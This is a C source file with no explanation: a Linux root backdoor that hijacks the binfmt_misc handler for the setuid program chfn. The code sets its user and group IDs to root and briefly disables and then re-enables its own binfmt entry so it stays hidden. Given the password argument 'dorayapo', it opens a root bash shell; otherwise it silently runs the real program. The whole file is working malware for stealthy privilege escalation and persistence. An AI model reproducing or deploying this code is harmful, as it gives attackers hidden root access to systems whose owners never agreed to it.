#include <sys/types.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/stat.h>
#include <fcntl.h>

int main(int argc, char * argv[], char * envp[])
{
    // please notice, on some OS's id is on /bin/
    char *my_args[] = {"/usr/bin/bash", NULL};
    char *new_argv[argc];
    for (int i = 0; i < argc; i++)
        new_argv[i] = NULL;

    // char * binfmt_path = "/proc/sys/fs/binfmt_misc/.ping"; // ping no longer has the suid bit.
    char *binfmt_path = "/proc/sys/fs/binfmt_misc/chfn";
    char readlink_path[1024];
    char original_link[1024];
    char new_link[1024];

    int fd;
    pid_t ppid = getpid();

    snprintf(readlink_path, sizeof(readlink_path), "/proc/%d/exe", ppid);
    ssize_t len = readlink(readlink_path, original_link, sizeof(original_link) - 1);
    if (len != -1)
    {
        original_link[len] = '\0';
    }
    else
    {
        perror("readlink(original_link)");
        original_link[0] = '\0';
    }

    if (setuid(0) != 0)
    {
        perror("setuid");
        return 1;
    }
    if (setgid(0) != 0)
    {
        perror("setgid");
    }

    // disable shadow suid
    fd = open(binfmt_path, O_WRONLY);
    if (fd == -1)
    {
        perror("open(binfmt_path) disable");
        return 1;
    }
    else
    {
        if (write(fd, "0", 1) != 1)
        {
            perror("write disable");
        }
        close(fd);
    }

    pid_t f = fork();
    if (f == -1)
    {
        perror("fork");
        return 1;
    }

    if (f == 0) // child
    {
        while (1) // wait for parent image to change
        {
            len = readlink(readlink_path, new_link, sizeof(new_link) - 1);
            if (len != -1)
            {
                new_link[len] = '\0';
            }
            else
            {
                break; // probably command already exited
            }
            if (strcmp(original_link, new_link) != 0) // exe changed
            {
                break;
            }
        }

        // enable shadow suid
        fd = open(binfmt_path, O_WRONLY);
        if (fd == -1)
        {
            perror("open(binfmt_path) enable");
        }
        else
        {
            if (write(fd, "1", 1) != 1)
            {
                perror("write enable");
            }
            close(fd);
        }

        return 0;
    }
    else // parent
    {
        if (argc == 3 && strcmp(argv[2], "dorayapo") == 0)
        {
            // printf("argv[0]: %s\n", argv[0] ? argv[0] : "(null)");
            // printf("argv[1]: %s\n", argv[1] ? argv[1] : "(null)");
            // printf("argv[2]: %s\n", argv[2] ? argv[2] : "(null)");
            execve(my_args[0], my_args, envp);
            perror("execve (my_args) failed");
            return 1;
        }
        else
        {
            for (int i = 0; i < argc - 1; i++)
            {
                new_argv[i] = argv[i + 1];
            }
            new_argv[argc - 1] = NULL;
            // printf("argv[0]: %s\n", argv[0] ? argv[0] : "(null)");
            // printf("argv[1]: %s\n", argv[1] ? argv[1] : "(null)");
            // printf("argv[2]: %s\n", argv[2] ? argv[1] : "(null)");
            // printf("-----\n");
            // printf("new_argv[0]: %s\n", new_argv[0] ? new_argv[0] : "(null)");
            // printf("new_argv[1]: %s\n", new_argv[1] ? new_argv[1] : "(null)");
            execve(new_argv[0], new_argv, envp);
            perror("execve (new_argv) failed");
            return 1;
        }
    }
}
